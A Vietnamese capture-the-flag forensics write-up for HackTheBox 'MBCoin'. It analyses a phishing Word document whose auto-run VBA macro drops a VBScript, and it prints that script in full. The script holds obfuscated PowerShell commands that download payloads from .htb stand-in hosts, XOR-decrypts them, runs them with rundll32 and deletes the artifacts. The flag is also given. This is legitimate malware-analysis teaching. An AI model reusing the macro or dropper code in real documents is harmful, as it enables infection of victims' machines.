---
title: "MBCoin"
description: "We have been actively monitoring the most extensive spear-phishing campaign in recent history for the last two months. This campaign abuses the current crypto..."
pubDate: 2026-05-27
lang: vi
category: writeup
ctf: "HTB Forensics"
difficulty: "Medium"
tags:
  - "Writeup"
  - "Forensics"
  - "HTB"
  - "Medium"
cover: "/images/covers/htb.jpg"
---

### 1. Analysis
* **Given:** một file pcapng tên `mbcoin.pcap` và một tài liệu Word `mbcoin.doc`
* **Description:** Trong hai tháng qua, chúng tôi đã tích cực theo dõi chiến dịch spear-phishing quy mô lớn nhất trong lịch sử gần đây. Chiến dịch này lợi dụng đợt sụp đổ của thị trường crypto để nhắm vào những người sở hữu crypto đang tuyệt vọng. Đội SOC của một công ty đã phát hiện và cung cấp cho chúng tôi một email độc hại cùng một số network traffic được đánh giá là liên quan đến việc người dùng mở tài liệu. Hãy phân tích các file được cung cấp và tìm hiểu chuyện gì đã xảy ra.
* **Hints:**   
    * Không có gợi ý

### 2. Investigation
Đầu tiên, mình phân tích tài liệu bằng `oletools`:

```bash
oleid mbcoin.doc
```

![](/images/posts/mbcoin/pic1.png)

Rõ ràng file này chứa VBA Macro khả nghi, nên mình chạy `olevba` để phân tích sâu hơn:

![](/images/posts/mbcoin/pic2.png)

```vb
Sub AutoOpen()
    Dim QQ1 As Object
    Set QQ1 = ActiveDocument.Shapes(1)
    Dim QQ2 As Object
    Set QQ2 = ActiveDocument.Shapes(2)
    RO = StrReverse("\ataDmargorP\:C")
    ROI = RO + StrReverse("sbv.nip")
    ii = StrReverse("")
    Ne = StrReverse("IZOIZIMIZI")
    WW = QQ1.AlternativeText + QQ2.AlternativeText
    MyFile = FreeFile
    Open ROI For Output As #MyFile
    Print #MyFile, WW
    Close #MyFile
    fun = Shell(StrReverse("sbv.nip\ataDmargorP\:C exe.tpircsc k/ dmc"), Chr(48))

    waitTill = Now() + TimeValue("00:00:05")
    While Now() < waitTill
    Wend
    MsgBox ("Unfortunately you are not eligable for free coin!")
    End

End Sub
```

VBA macro độc hại được kích hoạt qua `AutoOpen()`, nên nó sẽ tự chạy khi tài liệu được mở và bật macro. Đầu tiên macro lấy ra hai đối tượng shape từ tài liệu:
```vb
  Set QQ1 = ActiveDocument.Shapes(1)
  Set QQ2 = ActiveDocument.Shapes(2)
```

Sau đó nó deobfuscate đường dẫn đầu ra bằng `StrReverse()`:
```vb
RO = StrReverse("\ataDmargorP\:C")
ROI = RO + StrReverse("sbv.nip")
```
  
Đường dẫn giải ra là `C:\ProgramData\pin.vbs`. Payload VBScript thực tế được giấu trong trường `AlternativeText` của hai shape đó. Macro nối cả hai giá trị lại rồi ghi xuống ổ đĩa. Sau khi thả file xong, nó chạy payload bằng lệnh:

```bash
cmd /k cscript.exe C:\ProgramData\pin.vbs
```

Đến đây mục tiêu tiếp theo là lấy nội dung alt text của `QQ1` và `QQ2`. Vì đây là file `.doc` cũ nên mình không trích trực tiếp shape alternative text ra được, đành chuyển sang phân tích động (dynamic analysis) trong một máy ảo cô lập.

* **Warning:** Không chạy tài liệu này trên máy thật. Kể cả trong VM, nhớ chụp snapshot trước và giữ môi trường hoàn toàn cô lập.

Mình copy tài liệu độc hại vào VM, mở lên, bật macro, rồi kiểm tra đường dẫn thả file và thấy ngay file VBScript:

![](/images/posts/mbcoin/pic3.png)

Nội dung file độc hại trông như sau:

```vb
Dim WAITPLZ, WS, k, kl
WAITPLZ = DateAdd(Chr(115), 4, Now())
Do Until (Now() > WAITPLZ)
Loop

LL1 = "$Nano='JOOEX'.replace('JOO','I');sal OY $Nano;$aa='(New-Ob'; $qq='ject Ne'; $ww='t.WebCli'; $ee='ent).Downl'; $rr='oadFile'; $bb='(''http://priyacareers.htb/u9hDQN9Yy7g/pt.html'',''C:\ProgramData\www1.dll'')';$FOOX =($aa,$qq,$ww,$ee,$rr,$bb,$cc -Join ''); OY $FOOX|OY;"
LL2 = "$Nanoz='JOOEX'.replace('JOO','I');sal OY $Nanoz;$aa='(New-Ob'; $qq='ject Ne'; $ww='t.WebCli'; $ee='ent).Downl'; $rr='oadFile'; $bb='(''https://perfectdemos.htb/Gv1iNAuMKZ/jv.html'',''C:\ProgramData\www2.dll'')';$FOOX =($aa,$qq,$ww,$ee,$rr,$bb,$cc -Join ''); OY $FOOX|OY;"
LL3 = "$Nanox='JOOEX'.replace('JOO','I');sal OY $Nanox;$aa='(New-Ob'; $qq='ject Ne'; $ww='t.WebCli'; $ee='ent).Downl'; $rr='oadFile'; $bb='(''http://bussiness-z.htb/ze8pCNTIkrIS/wp.html'',''C:\ProgramData\www3.dll'')';$FOOX =($aa,$qq,$ww,$ee,$rr,$bb,$cc -Join ''); OY $FOOX|OY;"
LL4 = "$Nanoc='JOOEX'.replace('JOO','I');sal OY $Nanoc;$aa='(New-Ob'; $qq='ject Ne'; $ww='t.WebCli'; $ee='ent).Downl'; $rr='oadFile'; $bb='(''http://cablingpoint.htb/ByH5NDoE3kQA/vm.html'',''C:\ProgramData\www4.dll'')';$FOOX =($aa,$qq,$ww,$ee,$rr,$bb,$cc -Join ''); OY $FOOX|OY;"
LL5 = "$Nanoc='JOOEX'.replace('JOO','I');sal OY $Nanoc;$aa='(New-Ob'; $qq='ject Ne'; $ww='t.WebCli'; $ee='ent).Downl'; $rr='oadFile'; $bb='(''https://bonus.corporatebusinessmachines.htb/1Y0qVNce/tz.html'',''C:\ProgramData\www5.dll'')';$FOOX =($aa,$qq,$ww,$ee,$rr,$bb,$cc -Join ''); OY $FOOX|OY;"


HH9="po"
HH8="wers"
HH7="h"
HH6="ell "
HH0= HH9+HH8+HH7+HH6
Set Ran = CreateObject("wscript.shell")
Ran.Run HH0+LL1,Chr(48)
Ran.Run HH0+LL2,Chr(48)
Ran.Run HH0+LL3,Chr(48)
Ran.Run HH0+LL4,Chr(48)
Ran.Run HH0+LL5,Chr(48)
Wscript.Sleep(5000)
MM1 = "$b = [System.IO.File]::ReadAllBytes((('C:GPH'+'pr'+'og'+'ra'+'mdataG'+'PHwww1.d'+'ll')  -CrePLacE'GPH',[Char]92)); $k = ('6i'+'I'+'gl'+'o'+'Mk5'+'iRYAw'+'7Z'+'TWed0Cr'+'juZ9wijyQDj'+'KO'+'9Ms0D8K0Z2H5MX6wyOKqFxl'+'Om1'+'X'+'pjmYfaQX'+'acA6'); $r = New-Object Byte[] $b.length; for($i=0; $i -lt $b.length; $i++){$r[$i] = $b[$i] -bxor $k[$i%$k.length]}; if ($r.length -gt 0) { [System.IO.File]::WriteAllBytes((('C:Y9Apro'+'gramdat'+'a'+'Y'+'9Awww'+'.d'+'ll').REpLace(([chAr]89+[chAr]57+[chAr]65),[sTriNg][chAr]92)), $r)}"
MM2 = "$b = [System.IO.File]::ReadAllBytes((('C:GPH'+'pr'+'og'+'ra'+'mdataG'+'PHwww2.d'+'ll')  -CrePLacE'GPH',[Char]92)); $k = ('6i'+'I'+'pc'+'o'+'Mk5'+'iRYAw'+'7Z'+'TWed0Cr'+'juZ9wijyQDj'+'Au'+'9Ms0D8K0Z2H5MX6wyOKqFxl'+'Om1'+'P'+'pjmYfaQX'+'acA6'); $r = New-Object Byte[] $b.length; for($i=0; $i -lt $b.length; $i++){$r[$i] = $b[$i] -bxor $k[$i%$k.length]};  if ($r.length -gt 0) {[System.IO.File]::WriteAllBytes((('C:Y9Apro'+'gramdat'+'a'+'Y'+'9Awww'+'.d'+'ll').REpLace(([chAr]89+[chAr]57+[chAr]65),[sTriNg][chAr]92)), $r)}"
MM3 = "$b = [System.IO.File]::ReadAllBytes((('C:GPH'+'pr'+'og'+'ra'+'mdataG'+'PHwww3.d'+'ll')  -CrePLacE'GPH',[Char]92)); $k = ('6i'+'I'+'WG'+'o'+'Mk5'+'iRYAw'+'7Z'+'TWed0Cr'+'juZ9wijyQDj'+'OL'+'9Ms0D8K0Z2H5MX6wyOKqFxl'+'Om1'+'s'+'pjmYfaQX'+'acA6'); $r = New-Object Byte[] $b.length; for($i=0; $i -lt $b.length; $i++){$r[$i] = $b[$i] -bxor $k[$i%$k.length]}; if ($r.length -gt 0) { [System.IO.File]::WriteAllBytes((('C:Y9Apro'+'gramdat'+'a'+'Y'+'9Awww'+'.d'+'ll').REpLace(([chAr]89+[chAr]57+[chAr]65),[sTriNg][chAr]92)), $r)}"
MM4 = "$b = [System.IO.File]::ReadAllBytes((('C:GPH'+'pr'+'og'+'ra'+'mdataG'+'PHwww4.d'+'ll')  -CrePLacE'GPH',[Char]92)); $k = ('6i'+'I'+'oN'+'o'+'Mk5'+'iRYAw'+'7Z'+'TWed0Cr'+'juZ9wijyQDj'+'Py'+'9Ms0D8K0Z2H5MX6wyOKqFxl'+'Om1'+'G'+'pjmYfaQX'+'acA6'); $r = New-Object Byte[] $b.length; for($i=0; $i -lt $b.length; $i++){$r[$i] = $b[$i] -bxor $k[$i%$k.length]}; if ($r.length -gt 0) { [System.IO.File]::WriteAllBytes((('C:Y9Apro'+'gramdat'+'a'+'Y'+'9Awww'+'.d'+'ll').REpLace(([chAr]89+[chAr]57+[chAr]65),[sTriNg][chAr]92)), $r)}"
MM5 = "$b = [System.IO.File]::ReadAllBytes((('C:GPH'+'pr'+'og'+'ra'+'mdataG'+'PHwww5.d'+'ll')  -CrePLacE'GPH',[Char]92)); $k = ('6i'+'I'+'IE'+'o'+'Mk5'+'iRYAw'+'7Z'+'TWed0Cr'+'juZ9wijyQDj'+'YL'+'9Ms0D8K0Z2H5MX6wyOKqFxl'+'Om1'+'a'+'pjmYfaQX'+'acA6'); $r = New-Object Byte[] $b.length; for($i=0; $i -lt $b.length; $i++){$r[$i] = $b[$i] -bxor $k[$i%$k.length]}; if ($r.length -gt 0) {[System.IO.File]::WriteAllBytes((('C:Y9Apro'+'gramdat'+'a'+'Y'+'9Awww'+'.d'+'ll').REpLace(([chAr]89+[chAr]57+[chAr]65),[sTriNg][chAr]92)), $r)}"

Set Ran = CreateObject("wscript.shell")
Ran.Run HH0+MM1,Chr(48)
WScript.Sleep(500)
Ran.Run HH0+MM2,Chr(48)
WScript.Sleep(500)
Ran.Run HH0+MM3,Chr(48)
WScript.Sleep(500)
Ran.Run HH0+MM4,Chr(48)
WScript.Sleep(500)
Ran.Run HH0+MM5,Chr(48)

WScript.Sleep(15000)
OK1 = "cmd /c rundll32.exe C:\ProgramData\www.dll,ldr"
OK2 = "cmd /c del C:\programdata\www*"
OK3 = "cmd /c del C:\programdata\pin*"
Ran.Run OK1, Chr(48)
WScript.Sleep(1000)
Run.Run OK2, Chr(48)
Run.Run OK3, Chr(48)
```

File này cố tải 5 payload thông qua các biến bị obfuscate `LL1` đến `LL5`, tạo alias `OY` cho `iex`, rồi dùng `OY` để thực thi lệnh PowerShell. Các cặp URL và file đầu ra lần lượt là:

```ps1
(New-Object Net.WebClient).DownloadFile(http://priyacareers.htb/u9hDQN9Yy7g/pt.html, "C:\ProgramData\www1.dll")
(New-Object Net.WebClient).DownloadFile(https://perfectdemos.htb/Gv1iNAuMKZ/jv.html, "C:\ProgramData\www2.dll")
(New-Object Net.WebClient).DownloadFile(http://bussiness-z.htb/ze8pCNTIkrIS/wp.html, "C:\ProgramData\www3.dll")
(New-Object Net.WebClient).DownloadFile(http://cablingpoint.htb/ByH5NDoE3kQA/vm.html, "C:\ProgramData\www4.dll")
(New-Object Net.WebClient).DownloadFile(https://bonus.corporatebusinessmachines.htb/1Y0qVNce/tz.html, "C:\ProgramData\www5.dll")
```

Sau khi tải các file `html`, script chạy `MM1` đến `MM5`. Mỗi khối đọc một file rồi XOR để decrypt với một key được hardcode:

```ps1
[System.IO.File]::ReadAllBytes("C:\ProgramData\www1.dll")
$r[$i] = $b[$i] -bxor $k[$i % $k.length]
```

Rồi ghi kết quả đã decrypt ra `C:\ProgramData\www.dll`. Một chi tiết thú vị là cả năm đoạn giải mã đều ghi ra cùng một đường dẫn đầu ra, nên mỗi lần decrypt thành công sẽ ghi đè lên file trước đó.

Sau đó malware thực thi payload cuối cùng — cụ thể là hàm `ldr` — trước khi xóa sạch mọi artifact:

```vb
OK1 = "cmd /c rundll32.exe C:\ProgramData\www.dll,ldr"
OK2 = "cmd /c del C:\programdata\www*"
OK3 = "cmd /c del C:\programdata\pin*"
```

Vậy sau khi phân tích, mình extract 3 file `.html` là `pt.html`, `wp.html` và `vm.html` từ file `pcapng`, rồi dùng đúng logic của script để XOR giải mã payload. Kết quả mình thu được 2 file thực thi từ `pt.html` và `vm.html`:

```ps1
$inputFile = ".\<name>.html"
$outputFile = ".\<name>.exe"
$b = [System.IO.File]::ReadAllBytes($inputFile)
$k = "6iIgloMk5iRYAw7ZTWed0CrjuZ9wijyQDjKO9Ms0D8K0Z2H5MX6wyOKqFxlOm1XpjmYfaQXacA6"
$r = New-Object byte[] $b.Length

for ($i = 0; $i -lt $b.Length; $i++) {
    $r[$i] = $b[$i] -bxor $k[$i % $k.Length]
}

[System.IO.File]::WriteAllBytes($outputFile, $r)
# to check the magic bytes
# Write-Host $r 
```

![](/images/posts/mbcoin/pic4.png)

![](/images/posts/mbcoin/pic5.png)

Tiếp theo mình chạy `strings` xem có lấy được flag trực tiếp không nhưng không ăn thua, nên mình mở từng file trong `IDA` để phân tích sâu hơn. Với `payload1.exe` (từ `pt.html`), hàm `ldr` chỉ là red herring, còn `payload2.exe` (từ `vm.html`) mới cho flag. Điều này khớp với script độc hại vì `vm.html` là payload cuối cùng được decrypt thành công:

![](/images/posts/mbcoin/pic6.png)

![](/images/posts/mbcoin/pic7.png)

### 3. Solution
1. **Kết quả:** Flag là `HTB{wH4tS_4_sQuirReLw4fFl3?}`
